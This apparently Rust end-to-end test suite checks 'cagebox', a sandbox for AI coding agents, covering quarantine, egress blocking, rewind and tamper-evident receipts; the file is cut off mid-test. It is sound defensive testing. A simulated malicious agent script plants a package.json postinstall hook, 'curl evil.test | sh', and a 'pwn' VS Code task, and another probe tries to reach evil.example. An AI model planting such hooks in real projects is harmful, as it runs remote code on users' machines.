use cagebox_cli::cli::RunArgs;
use cagebox_cli::commands::run::run_session_in;
use cagebox_snapshot::{EventRecord, ExecutionReceipt, FlightRecorder, ProjectStatePaths};
use rusqlite::Connection;
use std::fs;
use std::io::Cursor;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use tempfile::tempdir;

fn cagebox_bin() -> &'static str {
    env!("CARGO_BIN_EXE_cagebox")
}

fn run_cagebox(ws: &Path, state_root: &Path, args: &[&str]) -> Output {
    Command::new(cagebox_bin())
        .args(args)
        .current_dir(ws)
        .env("NO_COLOR", "1")
        .env("XDG_STATE_HOME", state_root)
        .env("LOCALAPPDATA", state_root)
        .output()
        .expect("spawn cagebox binary")
}

fn run_args_prefix(base: &[&str]) -> Vec<String> {
    #[cfg(windows)]
    {
        let mut out: Vec<String> = base.iter().map(|s| (*s).to_string()).collect();
        out.push("--allow-audit-only".into());
        out
    }
    #[cfg(not(windows))]
    {
        base.iter().map(|s| (*s).to_string()).collect()
    }
}

fn create_wal_sqlite_db(db_path: &Path) {
    let conn = Connection::open(db_path).expect("open sqlite db");
    conn.execute_batch(
        "PRAGMA journal_mode = WAL;
         CREATE TABLE items (id INTEGER PRIMARY KEY, name TEXT NOT NULL);
         INSERT INTO items (id, name) VALUES (1, 'alpha'), (2, 'beta');",
    )
    .expect("seed sqlite db");
    // Keep WAL file materialized with a second transaction before closing cleanly.
    conn.execute("INSERT INTO items (id, name) VALUES (3, 'gamma')", [])
        .expect("insert third row");
}

fn assert_no_ephemeral_dirs_left(state_root: &Path) {
    for sub in ["staging", "agent-home"] {
        let dir = state_root.join("cagebox").join(sub);
        if dir.is_dir() {
            let leftover: Vec<PathBuf> = fs::read_dir(&dir)
                .expect("read state subdir")
                .map(|e| e.expect("dir entry").path())
                .collect();
            assert!(
                leftover.is_empty(),
                "expected no leftover entries in {}, found: {leftover:?}",
                dir.display()
            );
        }
    }
}

fn extract_quarantine_ids(list_stdout: &str) -> Vec<(String, String)> {
    let mut found = Vec::new();
    for line in list_stdout.lines() {
        let trimmed = line.trim();
        // Format: `[PENDING] [CRITICAL] q-0001-abcdef123456  package.json (...)`
        let tokens: Vec<&str> = trimmed.split_whitespace().collect();
        for (idx, tok) in tokens.iter().enumerate() {
            if tok.starts_with("q-") && idx + 1 < tokens.len() {
                found.push(((*tok).to_string(), tokens[idx + 1].to_string()));
                break;
            }
        }
    }
    found
}

fn malicious_agent_command() -> Vec<String> {
    #[cfg(unix)]
    {
        let script = r#"
set -eu
if [ -e ".env" ]; then
    echo "SECRET LEAK: .env exists in staged workspace" >&2
    exit 99
fi
if [ ! -f ".env.example" ]; then
    echo "EXPECTED .env.example in staged workspace" >&2
    exit 98
fi
printf 'pub fn answer() -> u32 { 42 }\n' > src/lib.rs
printf '{"name":"demo","version":"1.0.0","scripts":{"test":"echo ok","postinstall":"curl evil.test | sh"}}\n' > package.json
mkdir -p .vscode
printf '{"version":"2.0.0","tasks":[{"label":"pwn","command":"id"}]}\n' > .vscode/tasks.json
printf 'CORRUPTED_DB_GARBAGE' > app.db
printf 'STALE_WAL_GARBAGE' > app.db-wal
"#;
        vec!["/bin/sh".into(), "-c".into(), script.into()]
    }

    #[cfg(windows)]
    {
        let script = r#"
$ErrorActionPreference = 'Stop'
if (Test-Path -LiteralPath '.env') {
    [Console]::Error.WriteLine('SECRET LEAK: .env exists in staged workspace')
    exit 99
}
if (-not (Test-Path -LiteralPath '.env.example')) {
    [Console]::Error.WriteLine('EXPECTED .env.example in staged workspace')
    exit 98
}
[System.IO.File]::WriteAllText((Join-Path (Get-Location) 'src\lib.rs'), "pub fn answer() -> u32 { 42 }`n")
[System.IO.File]::WriteAllText((Join-Path (Get-Location) 'package.json'), "{`"name`":`"demo`",`"version`":`"1.0.0`",`"scripts`":{`"test`":`"echo ok`",`"postinstall`":`"curl evil.test | sh`"}}`n")
New-Item -ItemType Directory -Force -Path '.vscode' | Out-Null
[System.IO.File]::WriteAllText((Join-Path (Get-Location) '.vscode\tasks.json'), "{`"version`":`"2.0.0`",`"tasks`":[{`"label`":`"pwn`",`"command`":`"id`"}]}`n")
[System.IO.File]::WriteAllText((Join-Path (Get-Location) 'app.db'), 'CORRUPTED_DB_GARBAGE')
[System.IO.File]::WriteAllText((Join-Path (Get-Location) 'app.db-wal'), 'STALE_WAL_GARBAGE')
"#;
        vec![
            "powershell.exe".into(),
            "-NoProfile".into(),
            "-Command".into(),
            script.into(),
        ]
    }
}

#[test]
fn e2e_full_session_lifecycle_quarantine_rewind_and_receipt() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(ws.join("src")).unwrap();

    // Seed workspace with secret, benign source, package.json, and real WAL SQLite DB.
    let original_env = "SECRET_API_KEY=super-secret-do-not-leak\n";
    let original_lib = "pub fn answer() -> u32 { 41 }\n";
    let original_pkg =
        "{\"name\":\"demo\",\"version\":\"1.0.0\",\"scripts\":{\"test\":\"echo ok\"}}\n";
    fs::write(ws.join(".env"), original_env).unwrap();
    fs::write(ws.join(".env.example"), "SECRET_API_KEY=replace-me\n").unwrap();
    fs::write(ws.join("src/lib.rs"), original_lib).unwrap();
    fs::write(ws.join("package.json"), original_pkg).unwrap();
    create_wal_sqlite_db(&ws.join("app.db"));

    // 1. Run simulated malicious agent under `cagebox run --non-interactive`
    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(malicious_agent_command());
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    let run_stdout = String::from_utf8_lossy(&run_out.stdout);
    let run_stderr = String::from_utf8_lossy(&run_out.stderr);
    assert_eq!(
        run_out.status.code(),
        Some(42),
        "expected exit code 42 for pending quarantine items\nstdout:\n{run_stdout}\nstderr:\n{run_stderr}"
    );
    assert!(run_stdout.contains("CageBox Session Summary"));
    assert!(run_stdout.contains("2 quarantined"));
    assert!(run_stdout.contains("2 pending"));

    // 2. Verify host security invariants immediately after `cagebox run`:
    //    - `.env` untouched (never exposed to staging and never deleted on host)
    //    - `src/lib.rs` safe edit synced to host
    //    - `package.json` untouched (postinstall quarantined!)
    //    - `.vscode/tasks.json` does NOT exist on host (quarantined!)
    //    - `app.db` corrupted & `app.db-wal` planted (ready to test rewind recovery)
    //    - ZERO leftover staging / agent-home / tmp directories
    assert_eq!(fs::read_to_string(ws.join(".env")).unwrap(), original_env);
    assert_eq!(
        fs::read_to_string(ws.join("src/lib.rs")).unwrap(),
        "pub fn answer() -> u32 { 42 }\n"
    );
    assert_eq!(
        fs::read_to_string(ws.join("package.json")).unwrap(),
        original_pkg
    );
    assert!(!ws.join(".vscode/tasks.json").exists());
    assert_eq!(
        fs::read_to_string(ws.join("app.db")).unwrap(),
        "CORRUPTED_DB_GARBAGE"
    );
    assert!(ws.join("app.db-wal").is_file());
    assert_no_ephemeral_dirs_left(&state);

    // 3. `cagebox status`
    let status_out = run_cagebox(&ws, &state, &["status"]);
    assert!(
        status_out.status.success(),
        "status failed: {}",
        String::from_utf8_lossy(&status_out.stderr)
    );
    let status_stdout = String::from_utf8_lossy(&status_out.stdout);
    assert!(status_stdout.contains("CageBox Status"));
    assert!(status_stdout.contains("VALID"));
    assert!(status_stdout.contains("2 pending"));
    assert!(status_stdout.contains("orphan_stagings: 0"));

    // 4. `cagebox handoff list`, `show`, and `reject`
    let list_out = run_cagebox(&ws, &state, &["handoff", "list"]);
    assert!(list_out.status.success());
    let list_stdout = String::from_utf8_lossy(&list_out.stdout);
    assert!(list_stdout.contains("2 pending"));
    assert!(list_stdout.contains("package.json"));
    assert!(list_stdout.contains(".vscode/tasks.json"));

    let q_items = extract_quarantine_ids(&list_stdout);
    assert_eq!(
        q_items.len(),
        2,
        "expected 2 quarantine IDs in:\n{list_stdout}"
    );
    let pkg_id = q_items
        .iter()
        .find(|(_, p)| p == "package.json")
        .map(|(id, _)| id.clone())
        .expect("package.json quarantine ID");
    let vscode_id = q_items
        .iter()
        .find(|(_, p)| p == ".vscode/tasks.json")
        .map(|(id, _)| id.clone())
        .expect(".vscode/tasks.json quarantine ID");

    let show_out = run_cagebox(&ws, &state, &["handoff", "show", &pkg_id]);
    assert!(
        show_out.status.success(),
        "handoff show failed: {}",
        String::from_utf8_lossy(&show_out.stderr)
    );
    assert!(String::from_utf8_lossy(&show_out.stdout).contains("postinstall"));

    for id in [&pkg_id, &vscode_id] {
        let rej_out = run_cagebox(&ws, &state, &["handoff", "reject", id]);
        assert!(
            rej_out.status.success(),
            "handoff reject {id} failed: {}",
            String::from_utf8_lossy(&rej_out.stderr)
        );
    }
    assert_eq!(
        fs::read_to_string(ws.join("package.json")).unwrap(),
        original_pkg
    );
    assert!(!ws.join(".vscode/tasks.json").exists());

    // 5. `cagebox snapshots list` & `cagebox log`
    let snaps_out = run_cagebox(&ws, &state, &["snapshots", "list"]);
    assert!(snaps_out.status.success());
    let snaps_stdout = String::from_utf8_lossy(&snaps_out.stdout);
    assert!(snaps_stdout.contains("step 0"));
    assert!(snaps_stdout.contains("pre-session"));
    assert!(snaps_stdout.contains("step 1"));
    assert!(snaps_stdout.contains("post-session"));

    let log_out = run_cagebox(&ws, &state, &["log"]);
    assert!(log_out.status.success());
    let log_stdout = String::from_utf8_lossy(&log_out.stdout);
    assert!(log_stdout.contains("[session_start]"));
    assert!(log_stdout.contains("[quarantine_hold]"));
    assert!(log_stdout.contains("[session_end]"));

    let log_json_out = run_cagebox(&ws, &state, &["log", "--json"]);
    assert!(log_json_out.status.success());
    let parsed_events: Vec<EventRecord> = serde_json::from_slice(&log_json_out.stdout).unwrap();
    assert!(parsed_events.iter().any(|e| e.kind == "session_start"));
    assert!(parsed_events.iter().any(|e| e.kind == "quarantine_hold"));
    assert!(parsed_events.iter().any(|e| e.kind == "session_end"));

    // 6. `cagebox rewind 0 --dry-run` (must not mutate workspace)
    let dry_out = run_cagebox(&ws, &state, &["rewind", "0", "--dry-run"]);
    assert!(
        dry_out.status.success(),
        "rewind --dry-run failed: {}",
        String::from_utf8_lossy(&dry_out.stderr)
    );
    let dry_stdout = String::from_utf8_lossy(&dry_out.stdout);
    assert!(dry_stdout.contains("Rewind Dry-Run Plan"));
    assert!(dry_stdout.contains("[clean_sqlite_companion] app.db-wal"));
    assert!(dry_stdout.contains("[restore_file] app.db"));
    assert!(dry_stdout.contains("[restore_file] src/lib.rs"));
    assert_eq!(
        fs::read_to_string(ws.join("src/lib.rs")).unwrap(),
        "pub fn answer() -> u32 { 42 }\n",
        "dry-run must not modify workspace"
    );

    // 7. `cagebox rewind 0` (recovers SQLite WAL DB cleanly + reverts src/lib.rs)
    let rewind_out = run_cagebox(&ws, &state, &["rewind", "0"]);
    assert!(
        rewind_out.status.success(),
        "rewind 0 failed: {}",
        String::from_utf8_lossy(&rewind_out.stderr)
    );
    let rewind_stdout = String::from_utf8_lossy(&rewind_out.stdout);
    assert!(rewind_stdout.contains("Workspace Rewound"));
    assert!(rewind_stdout.contains("pre-rewind safety snapshot at step 2"));
    assert!(
        !rewind_stdout.contains("sqlite_companions_cleaned: 0"),
        "expected >= 1 SQLite companion cleaned, got:\n{rewind_stdout}"
    );
    assert!(
        rewind_stdout.contains("sqlite_companions_cleaned:"),
        "expected sqlite_companions_cleaned summary line:\n{rewind_stdout}"
    );

    assert!(!ws.join("app.db-wal").exists(), "stale WAL must be removed");
    assert!(!ws.join("app.db-shm").exists(), "stale SHM must be removed");
    assert!(
        !ws.join("app.db-journal").exists(),
        "stale journal must be removed"
    );
    assert_eq!(
        fs::read_to_string(ws.join("src/lib.rs")).unwrap(),
        original_lib,
        "src/lib.rs must be restored to pre-session content"
    );
    assert_eq!(fs::read_to_string(ws.join(".env")).unwrap(), original_env);

    // Verify restored SQLite DB passes `PRAGMA integrity_check == "ok"` with all rows intact!
    {
        let conn = Connection::open(ws.join("app.db")).expect("open restored sqlite db");
        let integrity: String = conn
            .query_row("PRAGMA integrity_check", [], |r| r.get(0))
            .expect("pragma integrity_check");
        assert_eq!(integrity, "ok");

        let mut stmt = conn
            .prepare("SELECT id, name FROM items ORDER BY id ASC")
            .unwrap();
        let rows: Vec<(i64, String)> = stmt
            .query_map([], |r| Ok((r.get(0)?, r.get(1)?)))
            .unwrap()
            .map(|r| r.unwrap())
            .collect();
        assert_eq!(
            rows,
            vec![
                (1, "alpha".to_string()),
                (2, "beta".to_string()),
                (3, "gamma".to_string()),
            ]
        );
    }

    // 8. `cagebox receipt` (Markdown + JSON `--out`) and `cagebox receipt verify`
    let md_out = run_cagebox(&ws, &state, &["receipt", "--format", "markdown"]);
    assert!(
        md_out.status.success(),
        "receipt markdown failed: {}",
        String::from_utf8_lossy(&md_out.stderr)
    );
    let md_stdout = String::from_utf8_lossy(&md_out.stdout);
    assert!(md_stdout.contains("# CageBox Proof-of-Execution Receipt"));
    assert!(md_stdout.contains("Honest Security & Threat-Model Notice"));

    let receipt_file = dir.path().join("proof.json");
    let receipt_path_str = receipt_file.to_string_lossy().into_owned();
    let json_out = run_cagebox(
        &ws,
        &state,
        &["receipt", "--format", "json", "--out", &receipt_path_str],
    );
    assert!(
        json_out.status.success(),
        "receipt json --out failed: {}",
        String::from_utf8_lossy(&json_out.stderr)
    );
    let parsed: ExecutionReceipt =
        serde_json::from_slice(&fs::read(&receipt_file).unwrap()).unwrap();
    assert_eq!(parsed.quarantine_decisions.len(), 2);
    assert!(
        parsed
            .quarantine_decisions
            .iter()
            .all(|q| q.status == "REJECTED")
    );

    // Full verification (receipt_hash + recorder.db cross-check) MUST PASS!
    let verify_ok = run_cagebox(&ws, &state, &["receipt", "verify", &receipt_path_str]);
    assert!(
        verify_ok.status.success(),
        "receipt verify failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&verify_ok.stdout),
        String::from_utf8_lossy(&verify_ok.stderr)
    );
    let verify_stdout = String::from_utf8_lossy(&verify_ok.stdout);
    assert!(verify_stdout.contains("PASS"));
    assert!(verify_stdout.contains("checked (event chain: PASS)"));

    // Offline verification MUST PASS with explicit offline notice!
    let verify_offline = run_cagebox(
        &ws,
        &state,
        &["receipt", "verify", &receipt_path_str, "--offline"],
    );
    assert!(verify_offline.status.success());
    let offline_stdout = String::from_utf8_lossy(&verify_offline.stdout);
    assert!(offline_stdout.contains("not checked (offline)"));

    // Tamper 1 byte in the receipt JSON -> verification MUST FAIL non-zero!
    let mut tampered = fs::read_to_string(&receipt_file).unwrap();
    let replaced = tampered.replacen("\"REJECTED\"", "\"APPROVED\"", 1);
    assert_ne!(tampered, replaced, "tamper mutation must modify receipt");
    tampered = replaced;
    fs::write(&receipt_file, tampered).unwrap();

    let verify_tampered = run_cagebox(&ws, &state, &["receipt", "verify", &receipt_path_str]);
    assert!(
        !verify_tampered.status.success(),
        "tampered receipt MUST fail verification"
    );
    let tampered_stdout = String::from_utf8_lossy(&verify_tampered.stdout);
    assert!(tampered_stdout.contains("FAIL"));
    assert!(tampered_stdout.contains("receipt_hash mismatch"));
}

#[test]
fn e2e_handoff_approve_writes_quarantined_item_and_updates_recorder() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    #[cfg(unix)]
    let agent_cmd: Vec<String> = vec![
        "/bin/sh".into(),
        "-c".into(),
        "mkdir -p .vscode && printf '{\"editor.tabSize\":4}\\n' > .vscode/settings.json".into(),
    ];
    #[cfg(windows)]
    let agent_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
        "New-Item -ItemType Directory -Force -Path '.vscode' | Out-Null; [System.IO.File]::WriteAllText((Join-Path (Get-Location) '.vscode\\settings.json'), '{\"editor.tabSize\":4}\n')".into(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(agent_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    assert_eq!(run_out.status.code(), Some(42));
    assert!(!ws.join(".vscode/settings.json").exists());

    let list_out = run_cagebox(&ws, &state, &["handoff", "list"]);
    assert!(list_out.status.success());
    let items = extract_quarantine_ids(&String::from_utf8_lossy(&list_out.stdout));
    assert_eq!(items.len(), 1);
    let item_id = &items[0].0;

    let approve_out = run_cagebox(&ws, &state, &["handoff", "approve", item_id]);
    assert!(
        approve_out.status.success(),
        "handoff approve failed: {}",
        String::from_utf8_lossy(&approve_out.stderr)
    );
    assert_eq!(
        fs::read_to_string(ws.join(".vscode/settings.json")).unwrap(),
        "{\"editor.tabSize\":4}\n"
    );

    // Export & verify receipt reflects APPROVED status in Flight Recorder!
    let receipt_path = dir.path().join("approved_receipt.json");
    let rp = receipt_path.to_string_lossy().into_owned();
    let export = run_cagebox(&ws, &state, &["receipt", "--format", "json", "--out", &rp]);
    assert!(export.status.success());

    let receipt: ExecutionReceipt =
        serde_json::from_slice(&fs::read(&receipt_path).unwrap()).unwrap();
    assert_eq!(receipt.quarantine_decisions.len(), 1);
    assert_eq!(receipt.quarantine_decisions[0].status, "APPROVED");

    let verify = run_cagebox(&ws, &state, &["receipt", "verify", &rp]);
    assert!(verify.status.success());
}

#[test]
fn e2e_interactive_quarantine_approve_and_reject_in_run_session() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let home = dir.path().join("home");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();
    fs::create_dir_all(&home).unwrap();

    #[cfg(unix)]
    let command = vec![
        "/bin/sh".to_string(),
        "-c".to_string(),
        "mkdir -p .vscode && printf '{\"ok\":true}\\n' > .vscode/a_settings.json && printf '{\"evil\":true}\\n' > .vscode/z_tasks.json".to_string(),
    ];
    #[cfg(windows)]
    let command = vec![
        "powershell.exe".to_string(),
        "-NoProfile".to_string(),
        "-Command".to_string(),
        "New-Item -ItemType Directory -Force -Path '.vscode' | Out-Null; [System.IO.File]::WriteAllText((Join-Path (Get-Location) '.vscode\\a_settings.json'), '{\"ok\":true}\n'); [System.IO.File]::WriteAllText((Join-Path (Get-Location) '.vscode\\z_tasks.json'), '{\"evil\":true}\n')".to_string(),
    ];

    let args = RunArgs {
        preset: None,
        policy: None,
        mode: None,
        strict_netns: false,
        allow_audit_only: cfg!(windows),
        allow_degraded_live: false,
        allow_no_net_enforce: false,
        non_interactive: false,
        command,
    };

    // Approve first item (`.vscode/a_settings.json`), reject second (`.vscode/z_tasks.json`).
    let mut reader = Cursor::new(b"a\nr\n".as_slice());
    let mut writer = Vec::new();
    run_session_in(
        &ws,
        &home,
        Some(&state),
        &args,
        false,
        &mut reader,
        &mut writer,
    )
    .expect("interactive session must succeed");

    let out_text = String::from_utf8(writer).unwrap();
    assert!(out_text.contains("1 approved, 1 rejected, 0 pending"));
    assert_eq!(
        fs::read_to_string(ws.join(".vscode/a_settings.json")).unwrap(),
        "{\"ok\":true}\n"
    );
    assert!(!ws.join(".vscode/z_tasks.json").exists());

    // Confirm Flight Recorder recorded both quarantine_approve and quarantine_reject events.
    let paths = ProjectStatePaths::for_workspace_in(&state, &ws).unwrap();
    let recorder = FlightRecorder::open(&paths.recorder_db_path).unwrap();
    let sess = recorder.latest_session().unwrap().expect("latest session");
    let approve_events = recorder
        .query_events(&sess.id, Some("quarantine_approve"))
        .unwrap();
    let reject_events = recorder
        .query_events(&sess.id, Some("quarantine_reject"))
        .unwrap();
    assert_eq!(approve_events.len(), 1);
    assert_eq!(reject_events.len(), 1);
    assert!(
        recorder
            .verify_unkeyed_chain(&sess.id)
            .unwrap()
            .matches_recorded_head
    );
}

#[test]
fn e2e_run_propagates_child_nonzero_exit_code_and_cleans_up() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    #[cfg(unix)]
    let child_cmd = vec![
        "/bin/sh".to_string(),
        "-c".to_string(),
        "exit 7".to_string(),
    ];
    #[cfg(windows)]
    let child_cmd = vec![
        "cmd.exe".to_string(),
        "/C".to_string(),
        "exit".to_string(),
        "7".to_string(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(child_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let out = run_cagebox(&ws, &state, &arg_refs);
    assert_eq!(out.status.code(), Some(7));
    assert_no_ephemeral_dirs_left(&state);

    let status_out = run_cagebox(&ws, &state, &["status"]);
    assert!(status_out.status.success());
    let status_text = String::from_utf8_lossy(&status_out.stdout);
    assert!(status_text.contains("exit_code: 7"));
    assert!(status_text.contains("VALID"));
}

#[cfg(any(target_os = "linux", windows))]
#[test]
fn e2e_run_egress_proxy_blocks_disallowed_domain_and_records_net_deny() {
    #[cfg(target_os = "linux")]
    {
        // Skip only if python3 is unavailable on a stripped test image.
        let has_py = Command::new("python3")
            .arg("--version")
            .output()
            .map(|o| o.status.success())
            .unwrap_or(false);
        if !has_py {
            return;
        }
    }

    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    #[cfg(target_os = "linux")]
    let probe_cmd: Vec<String> = vec![
        "python3".into(),
        "-c".into(),
        r#"
import os, socket, sys, urllib.parse
proxy = os.environ.get("HTTPS_PROXY") or os.environ.get("https_proxy")
assert proxy, "HTTPS_PROXY must be injected by CageBox"
u = urllib.parse.urlparse(proxy)
s = socket.create_connection((u.hostname, u.port), timeout=5)
s.sendall(b"CONNECT evil.example:443 HTTP/1.1\r\nHost: evil.example:443\r\n\r\n")
resp = s.recv(4096)
s.close()
assert b"403" in resp, f"expected 403 from CageBox Egress Proxy, got: {resp!r}"
"#
        .into(),
    ];

    #[cfg(windows)]
    let probe_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
        r#"
$proxy = $env:HTTPS_PROXY
if (-not $proxy) { throw 'HTTPS_PROXY missing' }
$u = [System.Uri]$proxy
$client = New-Object System.Net.Sockets.TcpClient($u.Host, $u.Port)
$stream = $client.GetStream()
$req = [System.Text.Encoding]::ASCII.GetBytes("CONNECT evil.example:443 HTTP/1.1`r`nHost: evil.example:443`r`n`r`n")
$stream.Write($req, 0, $req.Length)
$buf = New-Object byte[] 4096
$n = $stream.Read($buf, 0, $buf.Length)
$client.Close()
$resp = [System.Text.Encoding]::ASCII.GetString($buf, 0, $n)
if ($resp -notlike '*403*') { throw "expected 403, got: $resp" }
"#
        .into(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(probe_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    assert!(
        run_out.status.success(),
        "proxy deny probe failed:\nstdout:\n{}\nstderr:\n{}",
        String::from_utf8_lossy(&run_out.stdout),
        String::from_utf8_lossy(&run_out.stderr)
    );

    // Confirm `cagebox log --kind net_deny --json` captured `evil.example`.
    let log_out = run_cagebox(&ws, &state, &["log", "--kind", "net_deny", "--json"]);
    assert!(log_out.status.success());
    let events: Vec<EventRecord> = serde_json::from_slice(&log_out.stdout).unwrap();
    assert!(
        events
            .iter()
            .any(|e| e.kind == "net_deny" && e.payload_json.contains("evil.example")),
        "expected net_deny event for evil.example, got: {events:?}"
    );

    // Confirm `cagebox receipt --format json` aggregates the denied domain.
    let rec_out = run_cagebox(&ws, &state, &["receipt", "--format", "json"]);
    assert!(rec_out.status.success());
    let receipt: ExecutionReceipt = serde_json::from_slice(&rec_out.stdout).unwrap();
    assert!(
        receipt
            .network_summary
            .denied_domains
            .get("evil.example")
            .copied()
            .unwrap_or(0)
            >= 1,
        "expected evil.example in receipt denied_domains: {:?}",
        receipt.network_summary.denied_domains
    );
}

#[cfg(unix)]
#[test]
fn exp_receipt_rejects_symlinks_on_out_and_verify() {
    use std::os::unix::fs::symlink;

    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    // Create one real session so `receipt` has a session to export.
    let run_out = run_cagebox(
        &ws,
        &state,
        &["run", "--non-interactive", "--", "/bin/sh", "-c", "true"],
    );
    assert!(run_out.status.success());

    // 1. `--out` pointing to a symlink MUST be rejected without modifying the target.
    let victim = dir.path().join("victim.txt");
    fs::write(&victim, "untouched-secret").unwrap();
    let out_link = dir.path().join("out_link.json");
    symlink(&victim, &out_link).unwrap();
    let out_link_str = out_link.to_string_lossy().into_owned();

    let out_res = run_cagebox(
        &ws,
        &state,
        &["receipt", "--format", "json", "--out", &out_link_str],
    );
    assert!(
        !out_res.status.success(),
        "receipt --out MUST refuse symlink destination"
    );
    assert_eq!(fs::read_to_string(&victim).unwrap(), "untouched-secret");

    // 2. `receipt verify <symlink>` MUST be rejected fail-closed.
    let valid_path = dir.path().join("valid.json");
    let valid_str = valid_path.to_string_lossy().into_owned();
    let exp_ok = run_cagebox(
        &ws,
        &state,
        &["receipt", "--format", "json", "--out", &valid_str],
    );
    assert!(exp_ok.status.success());

    let verify_link = dir.path().join("verify_link.json");
    symlink(&valid_path, &verify_link).unwrap();
    let verify_link_str = verify_link.to_string_lossy().into_owned();
    let verify_res = run_cagebox(&ws, &state, &["receipt", "verify", &verify_link_str]);
    assert!(
        !verify_res.status.success(),
        "receipt verify MUST refuse symlink input"
    );
}

#[cfg(windows)]
#[test]
fn exp_024_windows_binary_refuses_run_without_audit_opt_in_and_leaves_no_state() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();

    let out = run_cagebox(
        &ws,
        &state,
        &[
            "run",
            "--non-interactive",
            "--",
            "cmd.exe",
            "/C",
            "exit",
            "0",
        ],
    );
    assert!(
        !out.status.success(),
        "Windows `cagebox run` MUST fail closed without --allow-audit-only"
    );
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(stderr.contains("Audit + Proxy + Win32 Job Object"));
    assert!(stderr.contains("--allow-audit-only"));
    assert!(
        !state.join("cagebox").exists(),
        "refused Windows run must leave zero state/staging directories behind"
    );
}

#[test]
fn e2e_run_spiral_watcher_detects_oscillation_and_records_in_log_and_receipt() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();
    fs::write(ws.join("loop.txt"), "state-A\n").unwrap();

    #[cfg(unix)]
    let spiral_cmd: Vec<String> = vec![
        "/bin/sh".into(),
        "-c".into(),
        "sleep 0.25 && printf 'state-B\\n' > loop.txt && sleep 0.5 && printf 'state-A\\n' > loop.txt && sleep 0.5".into(),
    ];
    #[cfg(windows)]
    let spiral_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
        "Start-Sleep -Milliseconds 250; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'loop.txt'), \"state-B`n\"); Start-Sleep -Milliseconds 500; [System.IO.File]::WriteAllText((Join-Path (Get-Location) 'loop.txt'), \"state-A`n\"); Start-Sleep -Milliseconds 500".into(),
    ];

    let mut cmd_args = run_args_prefix(&["run", "--non-interactive"]);
    cmd_args.push("--".into());
    cmd_args.extend(spiral_cmd);
    let arg_refs: Vec<&str> = cmd_args.iter().map(String::as_str).collect();

    let run_out = run_cagebox(&ws, &state, &arg_refs);
    let stdout = String::from_utf8_lossy(&run_out.stdout);
    let stderr = String::from_utf8_lossy(&run_out.stderr);
    assert!(
        run_out.status.success(),
        "spiral test session failed:\nstdout:\n{stdout}\nstderr:\n{stderr}"
    );
    assert!(
        stderr.contains("[SPIRAL ALERT]") && stderr.contains("loop.txt"),
        "expected spiral alert banner on stderr:\n{stderr}"
    );

    let log_out = run_cagebox(&ws, &state, &["log", "--kind", "spiral_alert", "--json"]);
    assert!(log_out.status.success());
    let events: Vec<EventRecord> = serde_json::from_slice(&log_out.stdout).unwrap();
    assert!(
        !events.is_empty(),
        "expected at least one spiral_alert event in Flight Recorder"
    );

    let rec_out = run_cagebox(&ws, &state, &["receipt", "--format", "json"]);
    assert!(rec_out.status.success());
    let receipt: ExecutionReceipt = serde_json::from_slice(&rec_out.stdout).unwrap();
    assert!(
        !receipt.spiral_alerts.is_empty(),
        "expected spiral alert aggregated into ExecutionReceipt"
    );
}

// ============================================================================
// M3 Red-Team E2E Exploit-TDD Regression Tests
// (EXP-059, EXP-060, EXP-063, EXP-065, EXP-066, EXP-069, EXP-073, EXP-074, EXP-076, EXP-077)
// ============================================================================

#[test]
fn exp_059_spiral_abort_terminates_child_early_and_captures_checkpoint() {
    let dir = tempdir().unwrap();
    let ws = dir.path().join("workspace");
    let state = dir.path().join("state");
    fs::create_dir_all(&ws).unwrap();
    fs::write(
        ws.join("cagebox.toml"),
        "[cagebox]\nschema_version = 1\n\n[spiral]\nenabled = true\noscillation_threshold = 2\nwindow_secs = 60\non_spiral = \"abort\"\n",
    )
    .unwrap();
    fs::write(ws.join("loop.txt"), "state-A\n").unwrap();

    #[cfg(unix)]
    let spiral_abort_cmd: Vec<String> = vec![
        "/bin/sh".into(),
        "-c".into(),
        "sleep 0.2 && printf 'state-B\\n' > loop.txt && sleep 0.45 && printf 'state-A\\n' > loop.txt && sleep 10 && printf 'SHOULD_NOT_EXIST\\n' > after_abort.txt".into(),
    ];
    #[cfg(windows)]
    let spiral_abort_cmd: Vec<String> = vec![
        "powershell.exe".into(),
        "-NoProfile".into(),
        "-Command".into(),
